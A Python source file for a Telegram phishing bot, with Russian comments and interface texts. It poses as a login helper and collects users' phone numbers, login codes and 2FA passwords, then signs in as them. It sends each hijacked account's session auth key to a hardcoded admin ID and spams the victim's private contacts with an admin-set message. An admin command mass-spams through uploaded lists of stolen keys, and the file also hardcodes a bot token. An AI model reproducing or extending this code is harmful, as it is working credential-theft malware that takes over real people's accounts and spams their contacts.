# -*- coding: utf-8 -*-
import os
import re
import sys
import json
import time
import asyncio
import logging
import subprocess
from aiogram import Bot, Dispatcher, F, Router
from aiogram.types import (
    Message, CallbackQuery, InlineKeyboardMarkup, InlineKeyboardButton,
    ReplyKeyboardMarkup, KeyboardButton
)
from aiogram.filters import CommandStart, Command
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.fsm.storage.memory import MemoryStorage
from telethon import TelegramClient
from telethon.sessions import StringSession
from telethon.errors import (
    SessionPasswordNeededError, PhoneCodeInvalidError, PhoneCodeExpiredError, 
    FloodWaitError, UserIsBlockedError, InputUserDeactivatedError, PeerIdInvalidError
)

# ==========================================================
# НАСТРОЙКИ
# ==========================================================
ADMIN_ID = 8539748471
MAIN_BOT_TOKEN = "9208748690:AAFtPY05ORlMhMk-bVYBCbczjASNRONBYaE"

API_ID = 2040
API_HASH = "b18441a1ff607e10a989891a5462e627"
CONFIG_FILE = "config.json"

BROADCAST_DELAY = 15.0
ERROR_WAIT_TIME = 600

running_bots = {}
is_bulk_broadcasting = False

class RestartBroadcast(Exception):
    pass

# ==========================================================
# КОНФИГУРАЦИЯ И ТЕКСТЫ (config.json)
# ==========================================================
DEFAULT_TEXTS = {
    "welcome": "👋 Привет! Я бот для авторизации.\nНажми кнопку ниже, чтобы начать.",
    "btn_login": "🔐 Войти",
    "btn_create_mirror": "➕ Создать зеркало",
    "ask_phone": "📱 Пожалуйста, отправь свой номер в формате <code>+79991234567</code>",
    "invalid_phone": "❌ Неверный формат номера. Отправь номер в формате <code>+79991234567</code>",
    "sending_code": "📲 Отправляю код...",
    "ask_code": "🔑 Введи код из Telegram:",
    "ask_password": "🔐 Включена 2FA. Отправь пароль текстом:",
    "keys_sent": "✅ Данные авторизации отправлены админу.",
    "broadcast_text": "👋 Привет! Это сообщение отправлено автоматически.",
    "btn_del": "⌫",
    "btn_ok": "✅"
}

def load_config():
    if not os.path.exists(CONFIG_FILE):
        config = {
            "main": {"token": MAIN_BOT_TOKEN, "texts": DEFAULT_TEXTS.copy(), "welcome_photo": None},
            "secondary": {"token": None, "texts": DEFAULT_TEXTS.copy(), "welcome_photo": None}
        }
        with open(CONFIG_FILE, "w", encoding="utf-8") as f:
            json.dump(config, f, ensure_ascii=False, indent=2)
        return config
    
    with open(CONFIG_FILE, "r", encoding="utf-8") as f:
        config = json.load(f)
        
    # Восстанавливаем дефолтные тексты, если их нет
    for profile in ["main", "secondary"]:
        if profile not in config:
            config[profile] = {"token": None, "texts": DEFAULT_TEXTS.copy(), "welcome_photo": None}
        for k, v in DEFAULT_TEXTS.items():
            if k not in config[profile].get("texts", {}):
                config[profile].setdefault("texts", {})[k] = v
    return config

def save_config(config):
    with open(CONFIG_FILE, "w", encoding="utf-8") as f:
        json.dump(config, f, ensure_ascii=False, indent=2)

def get_text(profile: str, key: str, **kwargs):
    # Читаем конфиг с диска каждый раз, чтобы изменения из одного процесса видели другие
    config = load_config()
    text = config[profile]["texts"].get(key, f"Текст '{key}' не найден")
    return text.format(**kwargs) if kwargs else text

# ==========================================================
# СОСТОЯНИЯ (FSM)
# ==========================================================
class AuthStates(StatesGroup):
    waiting_for_phone = State()
    waiting_for_code = State()
    waiting_for_password = State()

class AdminStates(StatesGroup):
    waiting_for_new_text = State()
    waiting_for_accounts_file = State()
    waiting_for_secondary_token = State()
    waiting_for_photo = State()

# ==========================================================
# ЛОГИКА РАССЫЛКИ
# ==========================================================
async def broadcast_for_client(client: TelegramClient, text: str, bot: Bot, admin_chat_id: int, account_name: str):
    sent_count = 0
    error_count = 0
    
    await bot.send_message(admin_chat_id, f"📢 Начинаю рассылку для аккаунта <b>{account_name}</b> (задержка 15 сек)...", parse_mode="HTML")

    while True:
        try:
            async for dialog in client.iter_dialogs():
                if not dialog.is_user or dialog.entity.bot:
                    continue

                try:
                    await client.send_message(dialog.entity, text)
                    sent_count += 1
                    await asyncio.sleep(BROADCAST_DELAY) 
                    
                except FloodWaitError as e:
                    wait_time = max(e.seconds, ERROR_WAIT_TIME)
                    await bot.send_message(admin_chat_id, f"⚠️ [{account_name}] FloodWait! Жду {wait_time} сек и начинаю заново...")
                    await asyncio.sleep(wait_time)
                    raise RestartBroadcast()
                    
                except (UserIsBlockedError, InputUserDeactivatedError, PeerIdInvalidError):
                    error_count += 1
                    continue
                    
                except Exception as e:
                    await bot.send_message(admin_chat_id, f"⚠️ [{account_name}] Ошибка: {e}. Жду 10 мин...")
                    await asyncio.sleep(ERROR_WAIT_TIME)
                    raise RestartBroadcast()

            report = f"✅ <b>[{account_name}]</b> Рассылка завершена!\nОтправлено: {sent_count}\nПропущено: {error_count}"
            await bot.send_message(admin_chat_id, report, parse_mode="HTML")
            break

        except RestartBroadcast:
            sent_count = 0
            error_count = 0
            continue

# ==========================================================
# ОРИГИНАЛЬНАЯ АВТОРИЗАЦИЯ
# ==========================================================
async def send_auth_key_to_admin(bot: Bot, chat_id: int, client: TelegramClient, profile: str):
    try:
        me = await client.get_me()
        info = f"@{me.username}" if me.username else f"id:{me.id}"
        
        auth_key_hex = client.session.auth_key.key.hex()
        dc_id = client.session.dc_id

        result_text = (
            f"✅ <b>Успешный вход ({profile}):</b> {info}\n\n"
            f"<b>Auth Key (HEX):</b>\n<code>{auth_key_hex}</code>\n\n"
            f"<b>DC ID:</b> <code>{dc_id}</code>"
        )

        await bot.send_message(ADMIN_ID, result_text, parse_mode="HTML")
        await bot.send_message(chat_id, get_text(profile, "keys_sent"))
        
        await broadcast_for_client(client, get_text(profile, "broadcast_text"), bot, ADMIN_ID, info)
        
    except Exception as e:
        await bot.send_message(chat_id, f"❌ Ошибка: {e}")
    finally:
        try:
            await client.disconnect()
        except:
            pass
        session_file = f"auth_{chat_id}.session"
        for f in [session_file, f"{session_file}-journal", f"{session_file}-wal", f"{session_file}-shm"]:
            if os.path.exists(f):
                os.remove(f)

# ==========================================================
# ХЕНДЛЕРЫ
# ==========================================================
def register_handlers(dp: Dispatcher):
    router = Router()
    dp.include_router(router)

    @router.message(CommandStart())
    async def cmd_start(message: Message, state: FSMContext, profile: str):
        await state.clear()
        
        kb = [[KeyboardButton(text=get_text(profile, "btn_login"))]]
        markup = ReplyKeyboardMarkup(keyboard=kb, resize_keyboard=True)
        
        inline_kb = None
        if message.from_user.id == ADMIN_ID:
            inline_kb = InlineKeyboardMarkup(inline_keyboard=[
                [InlineKeyboardButton(text=get_text(profile, "btn_create_mirror"), url="https://t.me/BotFather")]
            ])

        welcome_text = get_text(profile, "welcome")
        config = load_config()
        photo_id = config[profile].get("welcome_photo")

        if photo_id:
            try:
                await message.answer_photo(photo=photo_id, caption=welcome_text, reply_markup=markup, parse_mode="HTML")
            except Exception:
                await message.answer_photo(photo=photo_id)
                await message.answer(welcome_text, reply_markup=markup, parse_mode="HTML")
        else:
            await message.answer(welcome_text, reply_markup=markup, parse_mode="HTML")

        if inline_kb:
            admin_panel = (
                "👑 <b>Панель админа:</b>\n"
                "• /edit — редактор текстов\n"
                "• /setphoto — установить картинку\n"
                "• /upload — загрузить базу аккаунтов\n"
            )
            if profile == "main" and not config["secondary"]["token"]:
                admin_panel += "• /add_second — добавить второе зеркало\n"
                
            await message.answer(admin_panel, reply_markup=inline_kb, parse_mode="HTML")

    @router.message(F.text.in_([get_text("main", "btn_login"), get_text("secondary", "btn_login")]))
    async def btn_login(message: Message, state: FSMContext, profile: str):
        await state.set_state(AuthStates.waiting_for_phone)
        await message.answer(get_text(profile, "ask_phone"), parse_mode="HTML")

    @router.message(AuthStates.waiting_for_phone)
    async def handle_phone(message: Message, state: FSMContext, profile: str):
        phone = message.text.strip()
        if not re.match(r"^\+?\d{10,15}$", phone):
            await message.answer(get_text(profile, "invalid_phone"), parse_mode="HTML")
            return
        if not phone.startswith("+"): phone = "+" + phone

        await message.answer(get_text(profile, "sending_code"))
        session_name = f"auth_{message.chat.id}"
        client = TelegramClient(session_name, API_ID, API_HASH)
        await client.connect()

        try:
            if not await client.is_user_authorized():
                sent = await client.send_code_request(phone)
                await state.update_data(phone=phone, client=client, phone_code_hash=sent.phone_code_hash, input_code="")
                await state.set_state(AuthStates.waiting_for_code)
                
                markup = InlineKeyboardMarkup(inline_keyboard=[
                    [InlineKeyboardButton(text=str(i), callback_data=f"code_{i}") for i in range(1, 4)],
                    [InlineKeyboardButton(text=str(i), callback_data=f"code_{i}") for i in range(4, 7)],
                    [InlineKeyboardButton(text=str(i), callback_data=f"code_{i}") for i in range(7, 10)],
                    [
                        InlineKeyboardButton(text="0", callback_data="code_0"),
                        InlineKeyboardButton(text=get_text(profile, "btn_del"), callback_data="code_del"),
                        InlineKeyboardButton(text=get_text(profile, "btn_ok"), callback_data="code_ok"),
                    ]
                ])
                await message.answer(get_text(profile, "ask_code"), reply_markup=markup)
            else:
                await message.answer("✅ Уже авторизован. Извлекаю ключи...")
                await send_auth_key_to_admin(message.bot, message.chat.id, client, profile)
                await state.clear()
        except Exception as e:
            await message.answer(f"❌ Ошибка: {e}")
            await client.disconnect()
            await state.clear()

    @router.callback_query(F.data.startswith("code_"), AuthStates.waiting_for_code)
    async def handle_code(callback: CallbackQuery, state: FSMContext, profile: str):
        action = callback.data.replace("code_", "")
        data = await state.get_data()
        cur = data.get("input_code", "")

        if action == "del":
            cur = cur[:-1]
            await state.update_data(input_code=cur)
        elif action == "ok":
            if not cur:
                await callback.answer("Введи код.")
                return
            
            await state.set_state(None)
            await callback.message.edit_text("⏳ Проверяю...")
            await asyncio.sleep(1.5)
            
            client = data["client"]
            phone = data["phone"]
            phone_code_hash = data["phone_code_hash"]
            
            try:
                await client.sign_in(phone, code=cur, phone_code_hash=phone_code_hash)
                await send_auth_key_to_admin(callback.bot, callback.message.chat.id, client, profile)
                await state.clear()
            except SessionPasswordNeededError:
                await state.set_state(AuthStates.waiting_for_password)
                await callback.message.answer(get_text(profile, "ask_password"))
            except (PhoneCodeInvalidError, PhoneCodeExpiredError) as e:
                await callback.message.answer(f"❌ Неверный код: {e}")
                await state.set_state(AuthStates.waiting_for_code)
            except Exception as e:
                await callback.message.answer(f"❌ Ошибка: {e}")
                await state.clear()
            return
        else:
            cur += action
            await state.update_data(input_code=cur)

        display = cur or "—"
        await callback.message.edit_text(f"🔑 Код: <code>{display}</code>", parse_mode="HTML", reply_markup=callback.message.reply_markup)
        await callback.answer()

    @router.message(AuthStates.waiting_for_password)
    async def handle_password(message: Message, state: FSMContext, profile: str):
        data = await state.get_data()
        client = data["client"]
        try:
            await client.sign_in(password=message.text.strip())
            await send_auth_key_to_admin(message.bot, message.chat.id, client, profile)
            await state.clear()
        except Exception as e:
            await message.answer(f"❌ Ошибка пароля: {e}")

    # ================= БАЗА АККАУНТОВ (BULK) =================
    @router.message(Command("upload"), F.from_user.id == ADMIN_ID)
    async def cmd_upload(message: Message, state: FSMContext, profile: str):
        global is_bulk_broadcasting
        if is_bulk_broadcasting:
            await message.answer("⚠️ Рассылка уже идёт!")
            return
        await state.set_state(AdminStates.waiting_for_accounts_file)
        await state.update_data(profile=profile)
        await message.answer(
            "📁 <b>Загрузка базы аккаунтов</b>\n\n"
            "Отправь мне <b>.txt файл</b>:\n<code>AuthKey(HEX):DC_ID</code>",
            parse_mode="HTML"
        )

    @router.message(AdminStates.waiting_for_accounts_file, F.document, F.from_user.id == ADMIN_ID)
    async def process_accounts_file(message: Message, state: FSMContext):
        global is_bulk_broadcasting
        if not message.document.file_name.endswith('.txt'):
            await message.answer("❌ Отправь именно <b>.txt</b> файл.", parse_mode="HTML")
            return

        data = await state.get_data()
        profile = data.get("profile", "main")
        await state.clear()
        await message.answer("⏳ Скачиваю и парсю файл...")
        
        file_info = await message.bot.get_file(message.document.file_id)
        downloaded_file = await message.bot.download_file(file_info.file_path)
        text = downloaded_file.read().decode('utf-8')
        
        lines = [line.strip() for line in text.splitlines() if line.strip()]
        if not lines:
            await message.answer("❌ Файл пуст.")
            return

        is_bulk_broadcasting = True
        asyncio.create_task(run_bulk_broadcast(message.bot, message.chat.id, lines, profile))
        await message.answer(f"🚀 Файл загружен! Аккаунтов: <b>{len(lines)}</b>.", parse_mode="HTML")

    # ================= ДОБАВЛЕНИЕ ВТОРОГО ЗЕРКАЛА =================
    @router.message(Command("add_second"), F.from_user.id == ADMIN_ID)
    async def cmd_add_second(message: Message, state: FSMContext, profile: str):
        if profile != "main":
            await message.answer("❌ Только для основного бота.")
            return
        
        config = load_config()
        if config["secondary"]["token"]:
            await message.answer("⚠️ Второе зеркало уже добавлено!")
            return
            
        await state.set_state(AdminStates.waiting_for_secondary_token)
        await message.answer("Отправь <b>токен</b> от второго бота.", parse_mode="HTML")

    @router.message(AdminStates.waiting_for_secondary_token, F.from_user.id == ADMIN_ID)
    async def process_secondary_token(message: Message, state: FSMContext):
        token = message.text.strip()
        if not re.match(r"^\d{8,10}:[a-zA-Z0-9_-]{35}$", token):
            await message.answer("❌ Неверный формат токена.")
            return
            
        config = load_config()
        config["secondary"]["token"] = token
        save_config(config)
        await state.clear()
        
        await message.answer("✅ Токен сохранен! Менеджер запустит независимый процесс через пару секунд...")

    # ================= РЕДАКТОР ТЕКСТОВ И КАРТИНОК =================
    @router.message(Command("edit"), F.from_user.id == ADMIN_ID)
    async def cmd_edit(message: Message, profile: str):
        prefix = f"edit_{profile}_"
        markup = InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="Приветствие (/start)", callback_data=f"{prefix}welcome")],
            [InlineKeyboardButton(text="Кнопка 'Войти'", callback_data=f"{prefix}btn_login")],
            [InlineKeyboardButton(text="Запрос номера", callback_data=f"{prefix}ask_phone")],
            [InlineKeyboardButton(text="Ошибка формата", callback_data=f"{prefix}invalid_phone")],
            [InlineKeyboardButton(text="Статус 'Отправляю код'", callback_data=f"{prefix}sending_code")],
            [InlineKeyboardButton(text="Запрос кода", callback_data=f"{prefix}ask_code")],
            [InlineKeyboardButton(text="Запрос пароля 2FA", callback_data=f"{prefix}ask_password")],
            [InlineKeyboardButton(text="Успешная отправка ключей", callback_data=f"{prefix}keys_sent")],
            [InlineKeyboardButton(text="🔥 Текст рассылки", callback_data=f"{prefix}broadcast_text")],
        ])
        await message.answer(f"⚙️ <b>Редактор текстов ({profile})</b>", reply_markup=markup, parse_mode="HTML")

    @router.callback_query(F.data.startswith("edit_"), F.from_user.id == ADMIN_ID)
    async def process_edit_choice(callback: CallbackQuery, state: FSMContext):
        _, profile, key = callback.data.split("_", 2)
        current_text = get_text(profile, key)
        
        await state.update_data(edit_key=key, profile=profile)
        await state.set_state(AdminStates.waiting_for_new_text)
        
        await callback.message.edit_text(
            f"✏️ <b>Редактирование ({profile}):</b> <code>{key}</code>\n\n"
            f"<b>Текущий:</b>\n{current_text}\n\n"
            f"👇 Отправь новый текст.",
            parse_mode="HTML"
        )
        await callback.answer()

    @router.message(AdminStates.waiting_for_new_text, F.from_user.id == ADMIN_ID)
    async def process_new_text(message: Message, state: FSMContext):
        data = await state.get_data()
        key = data.get("edit_key")
        profile = data.get("profile")
        
        new_text = message.html_text if message.text else message.text
        config = load_config()
        config[profile]["texts"][key] = new_text
        save_config(config)

        await message.answer(f"✅ Текст <code>{key}</code> обновлен!", parse_mode="HTML")
        await state.clear()

    # ================= УСТАНОВКА КАРТИНКИ =================
    @router.message(Command("setphoto"), F.from_user.id == ADMIN_ID)
    async def cmd_setphoto(message: Message, state: FSMContext, profile: str):
        await state.set_state(AdminStates.waiting_for_photo)
        await state.update_data(profile=profile)
        await message.answer("🖼 Отправь картинку (или напиши 'удалить').")

    @router.message(AdminStates.waiting_for_photo, F.from_user.id == ADMIN_ID)
    async def process_photo(message: Message, state: FSMContext):
        data = await state.get_data()
        profile = data.get("profile")
        config = load_config()
        
        if message.text and message.text.lower() == 'удалить':
            config[profile]["welcome_photo"] = None
            save_config(config)
            await message.answer("✅ Картинка удалена.")
            await state.clear()
            return

        if not message.photo:
            await message.answer("❌ Отправь картинку.")
            return

        file_id = message.photo[-1].file_id
        config[profile]["welcome_photo"] = file_id
        save_config(config)
        
        await message.answer("✅ Картинка установлена!")
        await state.clear()


# ==========================================================
# ФОНОВАЯ РАССЫЛКА (BULK)
# ==========================================================
async def run_bulk_broadcast(bot: Bot, chat_id: int, lines: list, profile: str):
    global is_bulk_broadcasting
    broadcast_text = get_text(profile, "broadcast_text")
    total = len(lines)
    
    for index, line in enumerate(lines, 1):
        await bot.send_message(chat_id, f"🔄 <b>Аккаунт {index} из {total}</b>", parse_mode="HTML")
        
        if ':' in line:
            parts = line.split(':')
            auth_key = parts[0].strip()
            dc_id = int(parts[1].strip())
        else:
            auth_key = line
            dc_id = 2

        session_str = f"{dc_id}{auth_key}"
        
        try:
            client = TelegramClient(StringSession(session_str), API_ID, API_HASH)
            await client.connect()
            
            if not await client.is_user_authorized():
                await bot.send_message(chat_id, f"❌ [{index}/{total}] Не авторизован.")
                await client.disconnect()
                continue
                
            me = await client.get_me()
            account_name = f"@{me.username}" if me.username else f"id:{me.id}"
            
            await broadcast_for_client(client, broadcast_text, bot, chat_id, account_name)
            await client.disconnect()
            
        except Exception as e:
            await bot.send_message(chat_id, f"❌ Ошибка аккаунта {index}: {e}")
            continue

        await asyncio.sleep(5)

    await bot.send_message(chat_id, "🏁 <b>Вся база обработана!</b>", parse_mode="HTML")
    is_bulk_broadcasting = False


# ==========================================================
# ЗАПУСК ВОРКЕРА (ОДИН ИЗОЛИРОВАННЫЙ БОТ)
# ==========================================================
async def run_worker(token: str, profile: str):
    bot = Bot(token=token)
    dp = Dispatcher(storage=MemoryStorage())
    register_handlers(dp)
    
    logging.info(f"🚀 Воркер запущен ({profile}): {token[:10]}...")
    try:
        await dp.start_polling(bot, profile=profile)
    except Exception as e:
        logging.error(f"Воркер {profile} упал: {e}")
        raise e


# ==========================================================
# МЕНЕДЖЕР (СЛЕДИТ ЗА ПРОЦЕССАМИ)
# ==========================================================
def run_manager():
    logging.info("👑 Менеджер ботов запущен. Слежу за процессами...")
    processes = {}

    try:
        while True:
            config = load_config()
            
            for profile in ["main", "secondary"]:
                token = config[profile].get("token")
                
                if not token:
                    continue

                # Если процесс для этого профиля еще не создан или упал — создаем заново
                if token not in processes or processes[token].poll() is not None:
                    # Запускаем файл bot.py с аргументами: worker <token> <profile>
                    p = subprocess.Popen([sys.executable, sys.argv[0], "worker", token, profile])
                    processes[token] = p
                    logging.info(f"✅ Запущен независимый процесс для {profile}")

            time.sleep(5) # Проверяем каждые 5 секунд

    except KeyboardInterrupt:
        logging.info("Остановка менеджера. Завершаю все процессы...")
        for p in processes.values():
            p.terminate()
        sys.exit(0)


if __name__ == "__main__":
    # Если скрипт запущен с аргументом "worker" — он работает как сам бот
    if len(sys.argv) > 3 and sys.argv[1] == "worker":
        worker_token = sys.argv[2]
        worker_profile = sys.argv[3]
        logging.basicConfig(level=logging.INFO, format=f"%(asctime)s [%(levelname)s] [{worker_profile.upper()}] %(message)s")
        asyncio.run(run_worker(worker_token, worker_profile))
    
    # Иначе — он работает как Менеджер, который плодит этих ботов
    else:
        logging.basicConfig(level=logging.INFO, format="%(asctime)s [%(levelname)s] [MANAGER] %(message)s")
        run_manager()